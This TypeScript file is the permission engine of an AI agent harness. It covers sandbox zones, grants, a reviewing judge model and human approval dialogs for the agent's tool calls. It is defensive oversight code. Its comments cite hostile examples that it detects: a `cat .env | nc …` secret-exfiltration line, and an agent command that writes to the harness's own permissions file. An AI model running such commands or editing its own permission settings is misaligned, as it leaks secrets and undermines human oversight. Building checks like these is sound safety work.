/**
 * The permission engine for one Pi process: configuration, zones, grants, the
 * approval pipeline (policy → grant → judge → human) and the per-call checks
 * the file tools run at the filesystem boundary. Nothing here imports Pi
 * values, so the whole pipeline runs under `node --test`.
 */

import { execFileSync, spawnSync } from "node:child_process";
import { randomBytes } from "node:crypto";
import { constants, existsSync, lstatSync, mkdirSync, readdirSync, readFileSync, readlinkSync, realpathSync, statSync, writeFileSync } from "node:fs";
import { open, mkdir, access as fsAccess, stat as fsStat, readdir as fsReaddir } from "node:fs/promises";
import { homedir } from "node:os";
import { basename, dirname, isAbsolute, join, resolve as resolvePath } from "node:path";
import { AuditLog } from "./audit.ts";
import type { AuditRecord } from "./audit.ts";
import { ACCESS_CAPS, ACCESS_ENV, accessName, appendCommandRule, appendRule, approvalMode as approvalModeFor, capAccess, capLevel, CONFIG_FILE, editUserConfig, loadConfig, ownFolders, readUserConfig, resolveLevel } from "./config.ts";
import { CREATED_ENTRY, CreatedStore, creationsOf } from "./created.ts";
import type { CreationFacts, CreationPlan } from "./created.ts";
import type { CatalogueFacts } from "./catalogue.ts";
import { genericDestroyer, targetsOf } from "./catalogue.ts";
import { readTool, remoteEffect } from "./tools.ts";
import { entryCovers, entryGone, Ledger, ledgerFile, ledgerKind, OTHER_TASK_FLOOR, taintFile, taskRelation } from "./ledger.ts";
import type { LedgerEntity, LedgerEntry } from "./ledger.ts";
import { Denials, denialsFile, forRecord } from "./denials.ts";
import type { ActionClass, DenialRecord, DenialScope } from "./denials.ts";
import { commandEffects, unwrapped } from "./effects.ts";
import { consumerWords, groupOperand, passes, RUNTIME, runtimeOperand } from "./flow.ts";
import { offMachinePlace, runsElsewhere } from "./defaults.ts";
import { COMMAND_STARTS, commandText, LOCAL_CONSUMERS, namedRemote, OUTPUT_OPTIONS, OWN_CREDENTIAL, PLAIN_PROGRAMS, REMOTE_RUNNERS, secretByContent, TEXT_OPTIONS } from "./defaults.ts";
import { projectScripts, readText, scheduledLines, shellLines, triggeredHooks, unreadParts } from "./scripts.ts";
import type { ProjectScript } from "./scripts.ts";
import { apiDestroys, DELETING_SUBCOMMAND, folderPackage, typedTargets, withEnvOptions } from "./schema.ts";
import type { RuntimeOperand } from "./flow.ts";
import type { EffectClass } from "./effects.ts";
import type { LifecycleFacts } from "./lifecycle.ts";
import type { PullRequestFact } from "./entities.ts";
import type { AccessName, Capability, LevelName, PermissionsConfig } from "./config.ts";
import {
  anchorDirectories,
  dropExceptions,
  expandAbsolute,
  FIRST_INDEX_WAIT_MS,
  HomeIndexCache,
  listMatching,
  ripgrepFor,
  ripgrepGlobs,
  splitPatterns,
} from "./discover.ts";
import type { RipgrepFetch } from "./discover.ts";
import { globBase, hasGlob } from "./glob.ts";
import { GRANT_ENTRY, GrantStore, newGrant, REVOKE_ENTRY, ROOT_ENTRY, SEED_ENV, seedGrants } from "./grants.ts";
import type { Grant, GrantScope } from "./grants.ts";
import { listWords } from "./lexicon.ts";
import { checkDataConsent, checkExplicit, CONDITION_WORDS, consentText, describeAttribute, describeTarget, KEEP_WORDS, lineTargets, mentions, ownSpeech, ownText, QUESTION, repoName, scanConsents, scanDataConsent, targetOf } from "./explicit.ts";
import { capped, permissionCard, toolCardRow, toolTargets, urlHosts } from "./card.ts";
import { isMemoryPassFolder, isScratchFolder, isWorkspaceBotFolder } from "./scratch.ts";
import type { CardFacts, CardTarget, PermissionCard } from "./card.ts";
import type { ExplicitClaim, ExplicitFacts, ExplicitResult, LineTargets, OwnerWords, Target, TargetFacts } from "./explicit.ts";
import { answeredByConsent, conversationContext, judgePrompt, JUDGE_SYSTEM_PROMPT, parseVerdict } from "./judge.ts";
import type { Concern, JudgeEvidence, JudgeRequest } from "./judge.ts";
import { floorOf } from "./floor.ts";
import type { FloorHit, FloorSubject } from "./floor.ts";
import { describeGrade, gradesOf, kindGrades } from "./grades.ts";
import { isUnder, PathContext } from "./paths.ts";
import { above, levelFile, levelName, levelStamp, readLevelFile } from "./level.ts";
import { hostEnv } from "./host.ts";
import type { ChatHost, HostEntry, RequestHost, UiLike } from "./host.ts";
import type { Classification } from "./paths.ts";
import { decide, describe } from "./policy.ts";
import type { Verdict } from "./policy.ts";
import { compilePolicy, DEVICES, landstripStatus, splitSelf, startFilterProxy, tempDirs } from "./sandbox.ts";
import type { CompiledPolicy, ConcretePaths, FilterProxy, LandstripStatus } from "./sandbox.ts";
import { FIX_LEAD, FIX_LEAD_SYSTEM, RECHECK } from "./sandbox-host.ts";
import { benignEnv, systemLocation, quietSsh, categoryPattern, describePattern, fileSha256, filterInputs, isInert, patternError, patternMatches, resolveProgram, ruleCannotVouch, unwrap } from "./commands.ts";
import type { CommandRule } from "./commands.ts";
import { categoryOf, fileNamesOf, issuerOf, onlyReaches, uploadFiles, usesKey } from "./risk.ts";
import { assessCommand, assessOpaque, credentialSource, downloadsAndRuns, exfiltrates, SINK_PROGRAMS, installedProgram, lineFlow, listingSet, normalRefspec, redirectRisk, runtimeWriteSets, secretName, secretWrites, sinkOf, TIER_RANK, unresolvedWrites } from "./risk.ts";
import type { PatternFinding } from "./risk.ts";
import { globsIntersect, resolvePattern, resolveText } from "./resolve.ts";
import { codeOf, DELETE_NAMES, INTERPRETERS as INTERPRETER_TABLE, interpreterOf, optionCommands, scanCode, shebangInterpreter, signaledPids } from "./code.ts";
import type { Interpreter } from "./code.ts";
import type { Assessment, GitFacts, KillTarget, ProcessFacts, RiskFacts, Tier } from "./risk.ts";
import { INSPECT, inspectMatches, viewOf } from "./packs.ts";
import { literalOutput, parseShell, setGitTop, UNKNOWN } from "./shell.ts";
import type { ParsedLine, SimpleCommand } from "./shell.ts";

export const UNAVAILABLE_ENTRY = "cypher-permissions.unavailable";

export type { ChatHost, HostEntry, RequestHost, UiLike } from "./host.ts";

type Entry = HostEntry;

/** What a request needs from its host (host.ts `RequestHost`): the UI, the session, the judge's model and a way to stop the turn. */
export type RequestContext = RequestHost;

/**
 * How permission control treated one tool call: the `cypherPermissions`
 * record in its result's details, which Cypher shows on the call's row
 * (`cypher_proto::ToolPermission`).
 */
export interface PermissionRecord {
  /** `outside` the sandbox, `blocked` by it, `denied`, or a file access `allowed`. */
  outcome: "outside" | "blocked" | "denied" | "allowed";
  /** How long the approval lasts; `rule` when an earlier grant or rule allowed it. */
  scope?: "once" | "chat" | "always" | "rule";
  /** The command rule that let it run outside. */
  rule?: string;
  /** What the agent said the command was for. */
  purpose?: string;
}

/**
 * The last line of every permission dialog's title: what it is about, for
 * Cypher (`crates/harness/src/pi/wire.rs` `permission_prompt` strips it).
 */
const PROMPT_MARK = "cypher-permission: ";

/**
 * One `Label: value` line of a permission dialog's context. The value's own
 * line breaks (a multi-line command, an agent's reason) are indented, so the
 * fact stays one fact and nothing inside it can pass for a label, a
 * `Change:` block or the prompt line (`crates/ui/src/composer/permission_card.rs`
 * `parse`).
 */
export function fact(label: string, value: string): string {
  return `${label}: ${value.replace(/\r\n?/g, "\n").split("\n").join("\n  ")}`;
}

/**
 * The mark line: the kind, the call it gates and the permission card (card.ts, docs/design/permission-card.md §2),
 * as one line of JSON. The question above it is unchanged: an older client strips this line and ignores the card.
 */
export function promptLine(kind: "escalate" | "access" | "network" | "tool", toolCallId: string | undefined, card?: PermissionCard): string {
  return `\n${PROMPT_MARK}${JSON.stringify({ kind, ...(toolCallId ? { toolCallId } : {}), ...(card ? { card } : {}) })}`;
}

/** The card for an ask's facts; undefined when it can't be built (the dialog never depends on it). */
function cardOf(facts: CardFacts): PermissionCard | undefined {
  try {
    return permissionCard(facts);
  } catch {
    return undefined;
  }
}

export interface AccessRequest {
  capability: Capability;
  /** As the tool received it (relative, `~`, `@`). */
  path: string;
  /** The change, for writes the judge should see. */
  diff?: string;
  /**
   * What the write does to the file when it is more than a change of its contents (final pass; `patchOps`): a
   * patch's `*** Delete File:` deletes it, an `*** Update File:` with `*** Move to:` moves it away. Both destroy
   * the file at this path (the other-task floor, denials of a delete).
   */
  op?: "delete" | "move";
}

export interface CallInfo {
  tool: string;
  toolCallId?: string;
  command?: string;
  justification?: string;
}

/** What the floor's question at Full access came to (`Permissions.fullAccessCommand`). */
export type FullAccessOutcome = { ok: true } | { ok: false; reason: string; abort?: boolean };

export type AuthResult =
  /** `record`: set when an access went past the defaults (asked, or a grant or rule). */
  | { ok: true; approved: Approved; record?: PermissionRecord }
  | { ok: false; reason: string; abort?: boolean };

/** Canonical paths approved for one call, by capability. Write implies read. */
export class Approved {
  readonly read = new Set<string>();
  readonly write = new Set<string>();

  add(capability: Capability, path: string): void {
    this.read.add(path);
    if (capability === "write") this.write.add(path);
  }

  covers(capability: Capability, path: string): boolean {
    return capability === "read" ? this.read.has(path) : this.write.has(path);
  }

  /** `mkdir -p` of a directory on the way to an approved write. */
  coversParentOf(path: string): boolean {
    for (const approved of this.write) if (isUnder(approved, path)) return true;
    return false;
  }
}

export class PermissionDenied extends Error {
  readonly code = "EACCES";
}

const HUMAN = {
  once: "Allow once",
  chat: "Allow for this chat",
  always: "Always allow",
  deny: "Deny",
  stop: "Deny and stop",
} as const;

const DOMAIN_ONCE = "Allow for this command";

const RUN_ONCE = "Run once";

/** Local work: once, beside "Always in <project>". */
const ONCE = "Once";

/** The prefix of the option that keeps a rule for this project. */
const ALWAYS_IN = "Always in ";

/** What "Always in …" names when the project is a quick chat's scratch folder (scratch.ts): the chat, not its id. */
export const THIS_CHAT = "this chat";

/** Fallback label for "Always in …" when the project is a workspace bot folder without a display name. */
export const THIS_WORKSPACE = "this workspace";

/** Cap on a workspace display name on permission options/cards (`BOT_NAME_MAX_CHARS`). */
const WORKSPACE_NAME_MAX = 40;

/**
 * Clean a workspace display name (`CYPHER_BOT_NAME`) for a permission button ("Always in <name>"):
 * strip control characters, collapse whitespace onto a single line, trim, and cap length.
 */
export function sanitizeWorkspaceName(raw: string | undefined): string | undefined {
  if (!raw) return undefined;
  const clean = raw
    .replace(/[\u0000-\u001f\u007f]+/g, " ")
    .replace(/\s+/g, " ")
    .trim();
  return clean ? capped(clean, WORKSPACE_NAME_MAX) : undefined;
}

/** Dangerous work: until the user's next message. */
const TASK = "Allow for this task";

/**
 * A prompt that came back without a button: closed, timed out, or cut off by the turn ending. It is
 * not a refusal (round 3): only Deny (and Deny and stop) is. It is audited as `dismissed` (never
 * `deny`), keeps nothing, and the agent is told it was not answered rather than refused.
 */
function unanswered(choice: string | undefined, started: number, timeoutMs: number | null | undefined, signal: AbortSignal | undefined): "dismissed" | "timeout" | "aborted" | undefined {
  if (choice !== undefined && choice !== "") return undefined;
  if (signal?.aborted) return "aborted";
  if (typeof timeoutMs === "number" && Date.now() - started >= timeoutMs) return "timeout";
  return "dismissed";
}

/** What the agent is told about an unanswered prompt. */
const UNANSWERED = "Not run: the owner closed the permission prompt without answering. That is not a refusal; don't repeat it on your own. Ask them whether they want it, or continue without it.";


/** A reviewing model that failed to sign in (an expired session, a missing key). */
const AUTH_FAILURE = /authenticat|unauthori[sz]ed|\b401\b|\b403\b|expired|log ?in|sign ?in|credential|api key|forbidden/i;
/** A failure of the account rather than the request (the card's "auth" cause; it does not pause review like a sign-in). */
const QUOTA_FAILURE = /\b402\b|\b429\b|quota|rate.?limit|billing|insufficient (credit|balance|funds)/i;
/** A failure that means no reviewing model is set up at all (no provider, no model, no key): not an error of one. */
const NO_MODEL_FAILURE = /no (reviewing |title |helper )?model|no provider|not configured|no api key|model not found|unknown model|no models? (is |are )?(available|configured)/i;

/** The variable each command the agent runs carries (`ownsProcesses`). */
export const PROCESS_MARKER = "CYPHER_AGENT_CHAT";

/** How long an approval lasts: a grant's scope, or a rule for this project, or an existing grant or rule. */
export type Scope = GrantScope | "project" | "rule";

/**
 * The reviewing model's health file (`<agentDir>/cypher-permissions/judge-health.json`): a pause after failures,
 * and the last time no reviewing model decided (`lastFailure`, cleared by the next answer). The engine reads
 * `lastFailure.says` for Settings → Permissions (crates/engine/src/pi/permissions.rs `reviewer_problem`).
 */
interface ReviewHealth {
  pausedUntil?: number;
  reason?: string;
  timeouts?: number;
  lastFailure?: { at: string; cause: NonNullable<Review["cause"]>; says: string };
}

/** What Settings says when the last review found no working reviewing model, by cause (fixes 2026-12, item 3). */
export const REVIEW_FAILURE_SAYS: Readonly<Record<NonNullable<Review["cause"]>, string>> = {
  none: "No working reviewing model: requests the reviewing model would decide go to you. Choose one under Reviewing model.",
  auth: "The reviewing model couldn't sign in or is out of quota, so requests go to you. Sign in again or choose another model.",
  timeout: "The reviewing model didn't answer in time, so requests went to you.",
  error: "The reviewing model failed with an error, so requests went to you.",
  unreadable: "The reviewing model's answers couldn't be read, so requests went to you.",
};

/** How a review went: the decision, whether an approval keeps nothing, and the model's answer for the audit. */
interface Review {
  decision: "approve" | "ask-user";
  once: boolean;
  reason: string;
  state: "approved" | "asked" | "unavailable" | "paused";
  /** Why no reviewing model decided, for `unavailable` (card.ts `REVIEW_REASONS`, fixes 2026-12 item 3). */
  cause?: "none" | "auth" | "timeout" | "error" | "unreadable";
  audit?: Pick<AuditRecord, "judgeVerdict">;
  /** What the model quoted and named, for a danger (explicit.ts checks it). */
  claim?: ExplicitClaim;
  /** The concern an ask named (judge.ts `CONCERNS`). */
  concern?: Concern;
}

/**
 * Whether the owner's own words, as the code checked them (`JudgeEvidence`), answer a concern the judge
 * asked with (judge.ts `CONCERN_TABLE` `answeredByConsent`): a consent of a kind the code vouches for by
 * itself (typed, a plan, its card or an answer; a reply's assent is the judge's call), covering every
 * target the line names, not taken back since; for the installed app's data, owner words naming it.
 * Returns the words, or undefined. Round 3: "what the owner's previous turn already asked for, the judge
 * must let through".
 */
/** A denial, for the judge's evidence. */
function describeDenial(denial: DenialRecord): string {
  return `${denial.what} (denied ${denial.at.slice(0, 16).replace("T", " ")} UTC; same action, on ${denial.scopes.slice(0, 3).map((scope) => (scope.kind === "line" ? "the line itself" : `${scope.kind} ${scope.says?.[0] ?? scope.name}`)).join(", ")})`;
}

/** A file, domain or tool request in words, for a denial's record. */
function describeRequest(request: { capability: string; tool: string; domain?: string; toolInput?: string }, paths: readonly string[], home: string): string {
  if (request.domain !== undefined) return `reaching ${request.domain}`;
  if (request.toolInput !== undefined) return `the ${request.tool} tool (${request.toolInput.length > 120 ? `${request.toolInput.slice(0, 120)}…` : request.toolInput})`;
  return `${request.tool} ${request.capability} of ${paths.map((path) => displayPath(path, home)).join(", ")}`;
}

export function consentAnswers(concern: Concern | undefined, evidence: JudgeEvidence | undefined): string | undefined {
  if (concern === undefined || !answeredByConsent(concern) || !evidence) return undefined;
  if (concern === "installed-app" && evidence.installedData) return evidence.installedData.finding.ok ? evidence.installedData.finding.quote : undefined;
  return evidence.consents?.find((finding) => finding.ok && !finding.unread && finding.source !== "reply")?.quote;
}

/** The file a secret's word names for the card: `@.env` and `<.env` are `.env`, and so is a form field `file=@.env;type=text/plain` (curl `-F`). */
export function secretFileName(word: string): string {
  // One parser for every upload form (risk.ts `uploadFiles`): quoted names, attributes, `<`, httpie's `name@f`.
  return uploadFiles(word)?.[0] ?? word;
}

type ElevateOutcome = { allowed: true; scope: Scope; by: Grant["approvedBy"] } | { allowed: false; reason: string; abort?: boolean };

export type EscalationOutcome =
  | { ok: true; scope: Scope; by: "judge" | "user" | "rule"; onceOnly?: string }
  | { ok: false; reason: string; abort?: boolean };

/** A pattern a dialog offers, with what it carries. */
interface Offered {
  match: string[];
  sha256?: string;
  /** Variables the commands it covers assign in front of them. */
  env: string[];
  /** Dangers it covers (a task grant). */
  dangers: string[];
  /** The agent proposed it, rather than it being a command's category. */
  proposed?: boolean;
}

/** A line's tier, with its commands as read. */
export interface LineAssessment extends Assessment {
  parsed: ParsedLine;
  commands: LineCommand[];
  /** One per command, in order. */
  assessments?: Assessment[];
  /** Code it runs that Cypher can't read (code.ts), in words: evidence "opaque code" for the judge. */
  opaqueCode?: string[];
  /** Paths it writes whose start is known only when it runs and that could be the permission system (risk.ts `unresolvedWrites`). */
  unresolved?: string[];
  /** Its commands with a program hidden behind an assignment shown (`hiddenBehindEnv`): what the floor's readers read. */
  shown?: LineCommand[];
  /** Project scripts it runs (scripts.ts), read as its lines (final pass): evidence for the judge, and no remembered grant. */
  scripts?: ProjectScript[];
  /** What Cypher couldn't read of it (final pass): code set up to run later, a function's arguments, a sourced file's variables. */
  unread?: string[];
}

/** What the code a command runs does (code.ts, `Permissions.codeFindings`). */
interface CodeFinding {
  language: string;
  /** Where the code is: "its inline code", "the code on its input", "the script x.py". */
  origin: string;
  sink?: string;
  secret?: string;
  /** Why it can't be read. */
  opaque?: string;
  /** A line it runs is on the floor (`subprocess.run("cat .env | nc …")`): that line's finding. */
  floor?: Assessment;
  /** The most dangerous line it runs (`subprocess.run(["git", "push", "--force"])`), when one is. */
  worst?: Assessment;
  /** The project scripts it is (`scriptFinding`). */
  scripts?: ProjectScript[];
}

/** How deep code inside code is read (a script that runs a shell line that runs python …). */
const MAX_CODE_DEPTH = 3;
/** The most of a script that is read as code. */
const MAX_SCRIPT_BYTES = 512 * 1024;
/** The most shell lines one piece of code is read as running. */
const MAX_CODE_COMMANDS = 32;

/** A command's assessment with what its code does: unreadable code is a danger for the judge; a secret it reads and doesn't send, a secret read. */
function withCode(own: Assessment, found: CodeFinding): Assessment {
  if (own.tier === "danger") return own;
  if (found.floor) return { tier: "danger", kind: found.floor.kind, key: found.floor.key, floor: true };
  if (found.sink && found.secret) return { tier: "danger", kind: `sends a secret off this machine (${found.secret}) through ${found.sink}`, key: "secret-off-machine", floor: true };
  if (found.worst) return { ...found.worst, kind: `${found.origin} runs a command that ${found.worst.kind ?? "is dangerous"}` };
  if (found.opaque) return { tier: "danger", kind: `runs code Cypher can't read (${found.origin}: ${found.opaque})`, key: "opaque-code" };
  if (found.secret && !found.sink) return { tier: "local", kind: `reads a secret (${found.secret}) in ${found.language} code`, once: true, concern: "secret" };
  return own;
}

/** The scope Cypher's row shows: a project rule lasts like "always", a task grant like "once". */
function recordScope(scope: Scope): NonNullable<PermissionRecord["scope"]> {
  if (scope === "project") return "always";
  if (scope === "task") return "once";
  return scope;
}

function describeScope(scope: Scope, project: string): string {
  if (scope === "project") return `always in ${project}`;
  if (scope === "task") return "for this task";
  return scope;
}

/** The git directories of a repository's submodules (`modules/<name>`, a name with slashes nested, and their own submodules). */
function submoduleGitDirs(gitDir: string): string[] {
  const out: string[] = [];
  const walk = (dir: string, depth: number) => {
    if (depth > 6) return;
    let names: string[];
    try {
      names = readdirSync(dir);
    } catch {
      return;
    }
    for (const name of names) {
      const child = join(dir, name);
      try {
        if (!statSync(child).isDirectory()) continue;
      } catch {
        continue;
      }
      if (existsSync(join(child, "HEAD"))) {
        out.push(child);
        walk(join(child, "modules"), depth + 1);
      } else walk(child, depth + 1);
    }
  };
  walk(join(gitDir, "modules"), 0);
  return out;
}

/** A rule matches a command as written, or without ssh options that change nothing here (`quietSsh`). */
function matchesQuietly(pattern: readonly string[], words: readonly string[], worst = false): boolean {
  return patternMatches(pattern, words, worst) || patternMatches(pattern, quietSsh(words), worst);
}

/** The user messages on a branch. */
function userTurns(entries: readonly Entry[]): number {
  return entries.filter((entry) => entry.type === "message" && entry.message?.role === "user").length;
}

/** A process's environment, as `NAME=value` text; undefined when it cannot be read. */
function processEnvironment(pid: number): string | undefined {
  if (!Number.isInteger(pid) || pid <= 0) return undefined;
  if (process.platform === "linux") {
    try {
      return readFileSync(`/proc/${pid}/environ`, "latin1").split("\0").join("\n");
    } catch {
      return undefined;
    }
  }
  // macOS: `ps -E` appends the environment to the command line, for the user's own processes.
  const result = spawnSync("ps", ["-wwE", "-o", "command=", "-p", String(pid)], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 3000 });
  if (result.status !== 0 || !result.stdout.trim()) return undefined;
  // macOS hides the environment of its own binaries (`sleep`): no variable at all means unreadable.
  const words = result.stdout.trim().split(/\s+/);
  return words.some((word) => /^[A-Za-z_][A-Za-z0-9_]*=/.test(word)) ? words.join("\n") : undefined;
}

/** The installed app on macOS. */
const INSTALLED_APP = "/Applications/Cypher.app";

/** A process's program and working directory, each undefined when it cannot be read. */
function processPlace(pid: number): { program?: string; cwd?: string } {
  if (process.platform === "linux") {
    const link = (name: string) => {
      try {
        return readlinkSync(`/proc/${pid}/${name}`);
      } catch {
        return undefined;
      }
    };
    return { program: link("exe"), cwd: link("cwd") };
  }
  const run = (program: string, args: string[]) => {
    const result = spawnSync(program, args, { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 3000 });
    return result.status === 0 ? result.stdout : undefined;
  };
  // `lsof -Fn` prints `p<pid>`, then `fcwd`/`ftxt` and `n<path>` per file.
  const files = run("lsof", ["-a", "-p", String(pid), "-d", "cwd,txt", "-Fn"]) ?? "";
  let cwd: string | undefined;
  let program: string | undefined;
  let fd: string | undefined;
  for (const line of files.split("\n")) {
    if (line.startsWith("f")) fd = line.slice(1);
    else if (line.startsWith("n") && fd === "cwd") cwd ??= line.slice(1);
    else if (line.startsWith("n") && fd === "txt") program ??= line.slice(1);
  }
  program ??= run("ps", ["-o", "comm=", "-p", String(pid)])?.trim();
  return { program: program && isAbsolute(program) ? program : undefined, cwd };
}

/**
 * What a live process is known by, besides its pid (final pass): its command line and the ports it listens on, as
 * the producers that hand pids print or test them (`pgrep -f P` reads the command line, `lsof -t -i :PORT` the
 * ports). Empty when it can't be read or the process is gone (a gone process can't be stopped).
 */
export function processDescription(pid: number): string[] {
  if (!Number.isInteger(pid) || pid <= 0) return [];
  const run = (program: string, args: string[]) => {
    const result = spawnSync(program, args, { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 2000 });
    return result.status === 0 ? result.stdout : undefined;
  };
  const out: string[] = [];
  const command = run("ps", ["-o", "command=", "-p", String(pid)])?.trim();
  if (!command) return out;
  out.push(command);
  // `lsof -Fn` prints `n<address>` per socket: `*:5174`, `127.0.0.1:5174`, `[::1]:5174`.
  for (const line of (run("lsof", ["-a", "-p", String(pid), "-i", "-P", "-n", "-Fn"]) ?? "").split("\n")) {
    const port = /^n.*:(\d{1,5})(?:->|$)/.exec(line)?.[1];
    if (port) out.push(`:${port}`);
  }
  return out;
}

/** How often the reviewing model is asked before its silence or failure goes to the user: once, and one retry. */
const JUDGE_ATTEMPTS = 2;

const ESCALATE_HINT =
  "If the command needs what the sandbox withholds (files outside the project folders, credentials, keys, the keychain, other processes, system services), run it again with `escalate`: a reviewing model or the user decides whether it runs outside the sandbox.";

/** What command rules say about one bash call. */
export type CommandCheck =
  /** A `deny` rule matches: the call never runs. */
  | { kind: "deny"; reason: string }
  /** Every command in it is allowed outside the sandbox: by rules, or as an inspection (`inspected`). */
  | { kind: "outside"; rules: CommandRule[]; inspected?: boolean; tier?: Tier; why?: string }
  /** It runs in the sandbox unless an escalation is approved. */
  | { kind: "sandbox"; tier?: Tier; why?: string };

/** One command of a bash line, seen through its wrappers, with the directory it runs in (undefined: not known). */
interface LineCommand extends SimpleCommand {
  cwd: string | undefined;
  /** It runs code from its input that is known only when it runs (risk.ts). */
  stdinCode?: boolean;
  inert: boolean;
  /** The wrappers that only run it (`nohup`, `timeout 30`). */
  wrappers: string[];
  /** Values assigned in front of it and its wrappers' words. */
  carried: string[];
}

const DIRECTORY_BUILTINS: ReadonlySet<string> = new Set(["cd", "pushd", "popd"]);
/** Calls that delete files, in any language scanCode reads (round 6 step 2). */
const CODE_DELETES = new RegExp(
  `\\b(rmtree|rmSync|rmdirSync|unlinkSync|unlink|rmdir|removedirs|rm_rf|rm_r|rm_f|delete_file|deleteSync|FileUtils\\.rm\\w*|Files\\.delete\\w*|os\\.remove|fs\\.rm|fs\\.promises\\.rm|shutil\\.move|os\\.rename|File\\.delete|${Object.values(DELETE_NAMES)
    .flat()
    .filter((name) => /^[\w.:$]+\(?$/.test(name))
    .map((name) => name.replace(/\($/, "").replace(/[.*+?^${}()|[\]\\]/g, "\\$&"))
    .join("|")})\\s*\\(`,
);
/** Input keys of an MCP or extension tool that name a file (round 6 step 2). */
const TOOL_PATH_KEYS = /^(path|paths|file|files|filename|filepath|file_path|dir|directory|folder|target|destination|dest|source|src|from|to|uri|location|root)$/i;
/** Words of a tool's name by what it does to the files it names (round 6 step 2). */
const TOOL_VERBS = { change: ["write", "create", "edit", "update", "put", "save", "append", "patch", "replace", "set", "mkdir", "copy", "upload", "insert", "modify"], destroy: ["delete", "remove", "rm", "unlink", "trash", "move", "rename", "mv", "drop", "destroy", "purge", "erase", "rmdir"] };
/** `find`'s tests that pick some of what is under its roots (round 6 step 2). */
const FIND_TESTS = /^-(i?name|i?path|i?wholename|i?regex|newer\w*|[acm]time|[acm]min|size|empty|user|group|perm|links)$/;
/** Commands that destroy what they find under a root, the folder they run in (round 6 step 2): its whole subtree is their possible set. */
const ROOT_CLEANERS: readonly { program: string; sub: readonly string[] }[] = [{ program: "git", sub: ["clean"] }];

/** A danger's kind or key, by the action class a consent must ask for (lexicon.ts words). */
const UNREAD_ACTIONS: readonly [string, RegExp][] = [
  ["delete", /delet|remov|discard|destroy|wipe|prune|erase|\brm\b|undoes/i],
  ["stop", /stop|kill/i],
  ["push", /push|publish to|force/i],
  ["publish", /publish|release/i],
  ["merge", /merge|pull request/i],
  ["install", /install/i],
  ["apply", /deploy|appl|scale|chang/i],
  ["write", /write|writes/i],
  ["reach", /send|reach|upload/i],
];

/** The command a command runs (effects.ts `unwrapped`: `sudo`, `env`, `xargs`, …; and what `find -exec` runs). */
function runWords(words: readonly string[]): string[] {
  const inner = unwrapped(words);
  if (/^(find|fd)$/.test(basename(inner[0] ?? ""))) {
    const at = inner.findIndex((word) => /^-(exec|execdir|ok|okdir|x|X)$|^--exec/.test(word));
    if (at >= 0) {
      const run = inner.slice(at + 1);
      const end = run.findIndex((word) => word === ";" || word === "+");
      return unwrapped(end < 0 ? run : run.slice(0, end));
    }
  }
  return inner;
}

/** A script's text (round 5), or why it can't be read: not there, too large, a binary. */
function readScript(path: string): { text?: string; why?: string } {
  try {
    const stat = statSync(path);
    if (!stat.isFile()) return { why: "it isn't a file" };
    if (stat.size > MAX_SCRIPT_BYTES) return { why: `it is too large to read (${stat.size} bytes)` };
    const buffer = readFileSync(path);
    if (buffer.subarray(0, 8000).includes(0)) return { why: "it is a binary" };
    return { text: buffer.toString("utf8") };
  } catch {
    return { why: "it isn't there to read" };
  }
}

/** The interpreter a script's extension names (`.py` → python3), by code.ts `INTERPRETERS`. */
function extensionInterpreter(path: string): string | undefined {
  const dot = path.lastIndexOf(".");
  if (dot < 0) return undefined;
  const extension = path.slice(dot);
  const row = INTERPRETER_TABLE.find((candidate) => candidate.extensions.includes(extension));
  return row ? (row.language === "python" ? "python3" : row.language === "javascript" ? "node" : row.language === "shell" ? "sh" : row.language === "applescript" ? "osascript" : row.language === "r" ? "Rscript" : row.language === "tcl" ? "tclsh" : row.language) : undefined;
}

/** Shells and interpreters that run code from their input (code.ts `INTERPRETERS`): no script, no inline code. */
function readsCode(words: readonly string[]): boolean {
  return codeOf(words, UNKNOWN)?.source.from === "stdin";
}

/**
 * Code with the values the command's own assignments give its environment (round 5 step 2: `D=~/.cypher/…
 * node -e "fs.writeFileSync(process.env.D+'/permissions.json', …)"`): each read of such a variable, in any
 * language's spelling (`ENV_READ`), becomes the value's string literal, so the scanner sees the path it builds.
 */
const ENV_READ = (name: string) =>
  new RegExp(`(?:process\\.env\\.${name}\\b|process\\.env\\[['"]${name}['"]\\]|os\\.environ\\[['"]${name}['"]\\]|os\\.environ\\.get\\(\\s*['"]${name}['"]\\s*\\)|os\\.getenv\\(\\s*['"]${name}['"]\\s*\\)|ENV\\[['"]${name}['"]\\]|\\$ENV\\{${name}\\}|Sys\\.getenv\\(\\s*['"]${name}['"]\\s*\\)|getenv\\(\\s*['"]${name}['"]\\s*\\)|Deno\\.env\\.get\\(\\s*['"]${name}['"]\\s*\\)|\\$env:${name}\\b)`, "g");

function withAssignments(text: string, item: { env?: readonly string[]; envValues?: readonly string[] }): string {
  let out = text;
  for (const [index, name] of (item.env ?? []).entries()) {
    const value = item.envValues?.[index];
    if (value === undefined || value === UNKNOWN || !/^[A-Za-z_][A-Za-z0-9_]*$/.test(name)) continue;
    out = out.replace(ENV_READ(name), () => JSON.stringify(value));
  }
  return out;
}

/** How many entries and folders deep a folder is searched for a secret inside it (`secretInside`). */
const SECRET_SCAN_LIMIT = 4000;
const SECRET_SCAN_DEPTH = 8;

/** Variables bash itself reads: a line that assigns one changes how what follows runs. */
const SHELL_VARIABLES =
  /^(BASH\w*|LC_\w+|HIST\w*|COMP\w*|READLINE_\w+|EPOCH\w+|PATH|IFS|CDPATH|HOME|PWD|OLDPWD|ENV|GLOBIGNORE|EXECIGNORE|FIGNORE|PS[0-4]|PROMPT_COMMAND|TMPDIR|POSIXLY_CORRECT|SHELLOPTS|LANG|TIMEFORMAT|OPTIND|OPTERR|OPTARG|FUNCNEST|MAIL|MAILPATH|MAILCHECK|TMOUT|SHELL|UID|EUID|PPID|RANDOM|SRANDOM|SECONDS|LINENO|GROUPS|DIRSTACK|PIPESTATUS|HOSTNAME|HOSTTYPE|OSTYPE|MACHTYPE|COLUMNS|LINES|REPLY|INPUTRC|auto_resume|histchars)$/;

/** What the agent proposes when it asks to leave the sandbox. */
export interface EscalationProposal {
  /** Patterns that later matching commands may run outside without asking. */
  patterns?: string[][];
  /** What the commands are for, in plain words. */
  label?: string;
  reason?: string;
}

const ELEVATE_HINT =
  "If the access is needed, call request_permission with the paths (and, for bash, the exact command), then retry.";

/** Optional immutable git-probe cache shared across test runs over a fixed fixture machine. */
export interface GitProbeCache {
  roots: Map<string, { top?: string; gitDirs: string[]; gitDir?: string; common?: string }>;
  facts: Map<string, GitFacts | undefined>;
  repositories: Map<string, string | undefined>;
